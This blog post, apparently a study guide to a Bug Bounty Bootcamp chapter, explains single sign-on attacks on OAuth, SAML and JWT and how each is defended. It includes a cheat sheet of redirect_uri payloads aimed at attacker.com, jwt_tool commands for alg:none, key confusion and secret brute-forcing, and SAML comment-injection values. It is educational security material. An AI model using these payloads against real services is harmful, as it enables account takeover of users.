---
mermaid: true
title: "Bug Bounty Bootcamp: Part 20 - Single-Sign-On Security"
date: 2027-01-03 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, sso, oauth, saml, jwt, account-takeover, web-security, vickie-li]
description: "Breaking delegated login. A study guide built from Chapter 20 of Vickie Li's Bug Bounty Bootcamp: how SSO works, OAuth 2.0 flows and their bugs (redirect_uri abuse, missing state/CSRF, token/code leakage, pre-account-takeover via email), SAML flaws (signature stripping, XML signature wrapping, XXE), JWT weaknesses (alg:none, key confusion), and the defenses. Expanded with diagrams, extra sources and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-20-cover.png
  alt: "Bug Bounty Bootcamp Part 20 - Single-Sign-On Security"
series: "Bug Bounty Bootcamp"
toc: true
---

**Single Sign-On (SSO)** lets you log into one app using your identity from another — "Sign in with Google," enterprise SAML, OpenID Connect. It moves trust across domains, and wherever trust moves, it can be redirected, forged, or replayed. This part covers how SSO works, the recurring bugs in **OAuth 2.0** (redirect_uri abuse, missing `state`, code/token leakage, pre-account-takeover), **SAML** (signature stripping, XML signature wrapping, XXE), and **JWT** (`alg:none`, key confusion), plus how each is defended.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- **SSO** delegates authentication to an **identity provider (IdP)**; the app (**relying party / SP**) trusts the IdP's assertion of who you are.
- **OAuth 2.0** is for delegated *authorization* (often repurposed for login); **OpenID Connect** adds an identity layer on top; **SAML** is the enterprise XML-based standard.
- OAuth bugs cluster around **`redirect_uri` validation**, the missing/weak **`state`** parameter (CSRF), and **authorization code / token leakage** (often via open redirects or `Referer`).
- A classic chain is **pre-account-takeover**: link or pre-register the victim's email so the SSO login lands in an attacker-controlled account (or vice-versa).
- **SAML** bugs: **signature stripping/exclusion**, **XML Signature Wrapping (XSW)**, comment-injection canonicalization tricks, and **XXE** in assertions.
- **JWT** bugs: **`alg:none`**, **RS256→HS256 key confusion**, weak secrets, and unvalidated `kid`/`jku`.
- Defenses: exact `redirect_uri` matching, enforce `state`, validate signatures and audiences strictly, and bind tokens to the right party.

---

## How does SSO work?

Three parties: the **user**, the **identity provider (IdP)** that authenticates them, and the **relying party / service provider (SP)** — the app the user wants into. The app redirects the user to the IdP; the IdP authenticates and returns a signed proof (an authorization code + tokens in OAuth/OIDC, or a signed assertion in SAML); the app validates that proof and logs the user in.

```mermaid
flowchart LR
    U["User"] --> SP["App (relying party)"]
    SP -->|"redirect to login"| IDP["Identity Provider"]
    IDP -->|"authenticate"| U
    IDP -->|"signed proof<br/>(code/token/assertion)"| SP
    SP -->|"validate proof"| SESSION["Log user in"]
```

Every arrow is a trust transfer an attacker wants to redirect, forge, or replay. The bugs follow the arrows.

---

## OAuth 2.0 / OIDC bugs

```mermaid
flowchart TD
    OAUTH["OAuth / OIDC flow"] --> RU["redirect_uri handling"]
    OAUTH --> ST["state parameter"]
    OAUTH --> LEAK["code / token leakage"]
    OAUTH --> ACCT["account linking / email trust"]
    RU --> RU1["Loose match -> code sent to attacker"]
    ST --> ST1["Missing/unverified -> login CSRF / forced-link"]
    LEAK --> LEAK1["Open redirect / Referer leaks code or token"]
    ACCT --> ACCT1["Pre-account-takeover via unverified email"]
```

| Bug | How it works | Impact |
| --- | --- | --- |
| **Loose `redirect_uri`** | Provider matches by prefix/substring, or an allowed host has an open redirect → the **authorization code** is delivered to the attacker | Account takeover |
| **Missing/unvalidated `state`** | No CSRF binding on the callback → attacker forces the victim to complete a flow linking the attacker's IdP account, or logs the victim into the attacker's account | Forced account linking / login CSRF |
| **Code/token leakage** | `code` or token appears in a URL that leaks via `Referer`, logs, or an open redirect | Account takeover |
| **Implicit-flow token exposure** | Access token in the URL fragment exposed to scripts/redirects | Token theft |
| **Email-based account linking** | App links SSO identity to a local account by **email without verifying ownership** | Pre-account-takeover |

> **The `redirect_uri` is the crown jewel.** OAuth's authorization code is a bearer secret delivered to `redirect_uri`. If you can influence where it lands — via a loose match or an open redirect on an allowed host (Part 7) — you capture the code, exchange it, and log in as the victim. Test `redirect_uri` matching obsessively: extra path, subdomain, `@`, trailing slash, encoded characters.
{: .prompt-tip }

**Pre-account-takeover** is worth spelling out: if an app creates/links accounts by email returned from the IdP *without verifying the user controls that email*, an attacker can pre-register the victim's email locally (or link their own SSO to it) so that when the victim later logs in via SSO, they land in — or share — an attacker-controlled account.

---

## SAML bugs

SAML assertions are **signed XML**. The attacks target how the SP validates that signature:

- **Signature stripping / exclusion** — the SP accepts an assertion with the signature removed or not enforced; forge any identity.
- **XML Signature Wrapping (XSW)** — keep a validly signed element but wrap/relocate XML so the signature validates against the original while the SP *reads* an attacker-injected assertion.
- **Canonicalization / comment injection** — insert comments (`admin<!---->@evil`) so the signed bytes and the parsed value differ, letting you impersonate another user.
- **XXE in assertions** — the XML parser resolving external entities (Part 15) → file read/SSRF during assertion processing.
- **Audience / recipient not checked** — replay an assertion intended for a different SP.

```mermaid
flowchart LR
    SAML["SAML assertion (signed XML)"] --> STRIP["Strip signature -> forge identity"]
    SAML --> XSW["Signature wrapping -> signed + injected differ"]
    SAML --> COMMENT["Comment-injection -> parsed != signed"]
    SAML --> XXE2["XXE in assertion -> file read / SSRF"]
    STRIP --> ATO2["Impersonation / ATO"]
    XSW --> ATO2
    COMMENT --> ATO2
```

---

## JWT bugs

JSON Web Tokens are frequently the session/identity token in OIDC and custom SSO. Classic flaws:

| Bug | Idea |
| --- | --- |
| **`alg:none`** | Set the header algorithm to `none` and strip the signature; a lax verifier accepts the unsigned token |
| **RS256 → HS256 confusion** | Switch an asymmetric alg to HMAC and sign with the **public key** (which the server uses as the HMAC secret) |
| **Weak HMAC secret** | Brute-force a guessable `HS256` secret, then forge any token |
| **Unvalidated `kid`/`jku`/`x5u`** | Point key-location headers at an attacker-controlled key or inject via `kid` (path traversal/SQLi) |
| **Missing claim checks** | `exp`, `aud`, `iss` not validated → replay or cross-service token use |

The theme: verify the **signature with the right key and algorithm**, and validate **every security-relevant claim**. For deeper JWT cryptographic attacks, see the dedicated hunting material; here they appear as an SSO/token-trust failure.

```mermaid
flowchart TD
    JWT["JWT received"] --> ALG{"Algorithm enforced?"}
    ALG -->|"accepts none / confusion"| FORGE["Forge token -> impersonate"]
    JWT --> KEY{"Key source trusted?"}
    KEY -->|"kid/jku attacker-controlled"| FORGE
    JWT --> CLAIMS{"exp/aud/iss checked?"}
    CLAIMS -->|"No"| REPLAY["Replay / cross-service misuse"]
```

---

## How are SSO bugs prevented?

```mermaid
flowchart TD
    OA["OAuth/OIDC"] --> OA1["Exact redirect_uri match (registered)"]
    OA --> OA2["Enforce + verify state; use PKCE"]
    OA --> OA3["Verify email ownership before linking"]
    SA["SAML"] --> SA1["Mandatory signature validation;<br/>resist XSW; disable external entities"]
    SA --> SA2["Check audience/recipient/conditions"]
    JW["JWT"] --> JW1["Pin algorithm + key; validate exp/aud/iss"]
```

- **OAuth/OIDC** — register and match `redirect_uri` **exactly** (no wildcards/prefix); require and verify a strong, unpredictable **`state`**; adopt **PKCE**; and verify **email ownership** before linking identities.
- **SAML** — make signature validation **mandatory and robust** against wrapping/comment tricks, disable external entities in the XML parser, and validate audience/recipient/time conditions.
- **JWT** — pin the expected **algorithm and key**, reject `none` and algorithm switches, use strong secrets, don't trust client-supplied key locators, and validate all claims.
- Prefer well-audited libraries over hand-rolled validation for all three.

---

## Tools of the Trade

| Tool | Role |
| --- | --- |
| **Burp Repeater / Proxy** | Tamper `redirect_uri`, `state`, assertions, tokens |
| **jwt_tool** | JWT recon + `alg:none`, key-confusion, weak-secret, `kid`/`jku` attacks |
| **hashcat / john** | Brute-force weak HS256 JWT secrets |
| **SAML Raider** (Burp) | Edit, resign, and run XSW on SAML assertions |
| **jwt.io / jwt_tool -d** | Decode and inspect token claims |
| **Burp — OAuth/OIDC testing** + `.well-known` discovery | Map endpoints and flows |
| **interactsh** | Capture leaked codes/tokens/assertions out-of-band |

```mermaid
flowchart LR
    FLOW["Capture SSO flow"] --> OA["OAuth: tamper redirect_uri + drop state"]
    FLOW --> JW["JWT: jwt_tool all-attacks"]
    FLOW --> SA["SAML: SAML Raider - strip/XSW/comment"]
    OA --> LEAK["Open redirect on allowed host -> steal code"]
    JW --> FORGE["alg:none / RS256->HS256 forge"]
    SA --> IMP["Forge identity"]
    LEAK --> ATO["Account takeover (own test accounts)"]
    FORGE --> ATO
    IMP --> ATO
```

> **`jwt_tool` runs the whole JWT playbook.** One `--mode at` pass tries `alg:none`, signature stripping, key confusion, and known weak keys; add `-C -d wordlist` to brute a weak HS256 secret. Then forge a token for another identity and prove the takeover on your own account.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

OAuth `redirect_uri` tests (try each against the authorize endpoint):

```
redirect_uri=https://attacker.com
redirect_uri=https://app.target.com.attacker.com
redirect_uri=https://app.target.com@attacker.com
redirect_uri=https://app.target.com/../attacker        # path traversal/normalization
redirect_uri=https://app.target.com/callback/../../x
redirect_uri=https://app.target.com/cb?next=//attacker.com   # open redirect on allowed host
# also: drop the state param entirely, or reuse a fixed value (login CSRF / forced-link)
```

JWT attacks with jwt_tool:

```bash
jwt_tool <token> -d                       # decode + inspect claims (exp/aud/iss)
jwt_tool <token> -X a                     # alg:none
jwt_tool <token> -X k -pk public.pem      # RS256 -> HS256 key confusion
jwt_tool <token> -C -d /usr/share/wordlists/rockyou.txt   # brute weak HS256 secret
jwt_tool <token> -T                        # tamper claims interactively (forge sub/role)
```

SAML (via SAML Raider): decode the base64 assertion, then try: **remove** the `<Signature>` (stripping), relocate a signed element while injecting a second assertion (**XSW**), and inject a comment into the NameID (`admin<!---->@target.com`) to split signed-vs-parsed value. Also test audience/recipient replay to a different SP, and XXE inside the assertion (see Part 15).

Pre-account-takeover check: register a local account with the victim's email (unverified), then log in via SSO with that email — if they merge, you share/own the account.

---

## Good Practice and Common Pitfalls

- **Attack the trust transfers** — every redirect and signed proof is a target; follow the code/token/assertion end to end.
- **Hammer `redirect_uri` matching** and look for open redirects on allowed hosts — the OAuth code-theft chain is the big payout.
- **Always check `state`** — its absence is login CSRF / forced account linking.
- **Test email-based linking** for pre-account-takeover whenever an app offers both local and SSO login.
- **For SAML, test signature enforcement first** (strip it), then wrapping and comment tricks; don't forget XXE.
- **For JWT, test `alg:none` and key confusion** and verify claim validation.
- **Demonstrate takeover on your own test accounts** and capture codes/tokens only to your own infrastructure.

---

## Hands-On Practice

- Complete PortSwigger Academy **OAuth** labs (redirect_uri abuse, missing `state`, account linking) and **JWT** labs (`alg:none`, key confusion, weak secret).
- Chain an **open redirect** on an allowed host to steal an OAuth **authorization code** in a lab and complete the takeover.
- Reproduce a **pre-account-takeover** via unverified email linking against your own test accounts.
- In a SAML lab, perform a **signature-stripping** and a basic **XSW** attack; then enable strict validation and confirm they fail.
- Forge a JWT by switching **RS256→HS256** and signing with the public key against a vulnerable verifier.

---

## Frequently Asked Questions

**What's the difference between OAuth, OpenID Connect, and SAML?**  
OAuth 2.0 is an authorization framework — it lets an app obtain limited access to resources on a user's behalf — and it's widely repurposed for login. OpenID Connect is a thin identity layer built on top of OAuth that adds a standardized ID token and user-info, making it a proper authentication protocol. SAML is an older, XML-based standard common in enterprise SSO, where the identity provider returns a digitally signed XML assertion. All three delegate authentication to an identity provider that the relying party trusts; they just encode that trust differently.

**Why is the `redirect_uri` the focus of so many OAuth attacks?**  
Because the authorization code is a bearer secret the provider delivers to the `redirect_uri`, and whoever receives the code can exchange it for tokens and log in as the user. If the provider validates `redirect_uri` loosely — matching by prefix or substring, allowing extra path segments or subdomains — or if an allowed host has an open redirect, an attacker can make the code land on their own server. That's why testing exact-match behavior (trailing slashes, extra paths, subdomains, `@`, encoding) is the highest-value OAuth test.

**What is the `state` parameter and what breaks when it's missing?**  
`state` is an unpredictable value the app sends into the OAuth flow and verifies on the callback, binding the response to the session that initiated it — essentially CSRF protection for the login flow. When it's missing or not validated, an attacker can initiate a flow with their own identity provider account and trick the victim into completing it, forcibly linking the attacker's SSO identity to the victim's session (or logging the victim into the attacker's account), which can lead to account takeover or data capture.

**What is pre-account-takeover in SSO?**  
It's a chain that exploits apps that link or create accounts based on the email returned by the identity provider without verifying the user controls that email. An attacker pre-registers or pre-links the victim's email, so that when the victim later signs in via SSO, they're dropped into — or made to share — an account the attacker already controls. It's especially common where an app supports both local password accounts and SSO for the same email and doesn't reconcile ownership carefully.

**How do SAML signature-wrapping and `alg:none` JWT attacks work at a high level?**  
XML Signature Wrapping keeps a genuinely signed element in the SAML document but restructures the XML so the signature still validates against the original content while the service provider actually *reads* an attacker-injected assertion — letting you impersonate anyone despite a valid signature. The JWT `alg:none` attack sets the token's algorithm header to `none` and removes the signature; a verifier that doesn't pin the expected algorithm accepts the unsigned, attacker-crafted token. Both exploit the same root mistake: trusting attacker-influenced metadata about *how* to validate, instead of enforcing a fixed, correct validation.

---

## Related

- **[Part 19: Same-Origin Policy Vulnerabilities](/posts/bug-bounty-bootcamp-part-19-same-origin-policy-vulnerabilities/)** — the previous part; cross-domain trust in the browser.
- **[Part 7: Open Redirects](/posts/bug-bounty-bootcamp-part-7-open-redirects/)** — the classic way to steal OAuth codes.
- **[Part 15: XML External Entity (XXE)](/posts/bug-bounty-bootcamp-part-15-xml-external-entity-xxe/)** — the XXE path inside SAML assertion processing.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — OAuth to account takeover](https://book.hacktricks.xyz/pentesting-web/oauth-to-account-takeover)
* [PortSwigger research — Hidden OAuth attack vectors](https://portswigger.net/research/hidden-oauth-attack-vectors)
* [jwt_tool — JWT attack playbook](https://github.com/ticarpi/jwt_tool) · [SAML Raider](https://github.com/CompassSecurity/SAMLRaider)
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — disclosed OAuth/SAML/JWT takeover reports.
* [OAuth 2.0 Security Best Current Practice](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics) · [OpenID Connect Core](https://openid.net/specs/openid-connect-core-1_0.html)
* [PortSwigger — OAuth 2.0 vulnerabilities](https://portswigger.net/web-security/oauth) · [JWT attacks](https://portswigger.net/web-security/jwt) · [SAML](https://portswigger.net/web-security/saml)
* [OWASP — SAML Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SAML_Security_Cheat_Sheet.html) · [JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
* [CWE-347: Improper Verification of Cryptographic Signature](https://cwe.mitre.org/data/definitions/347.html)

---

SSO is about trusting *who someone is*. The next part is about what apps accidentally tell you without being asked: **Information Disclosure** — the leaks, in errors, headers, metadata and source, that arm every other attack.
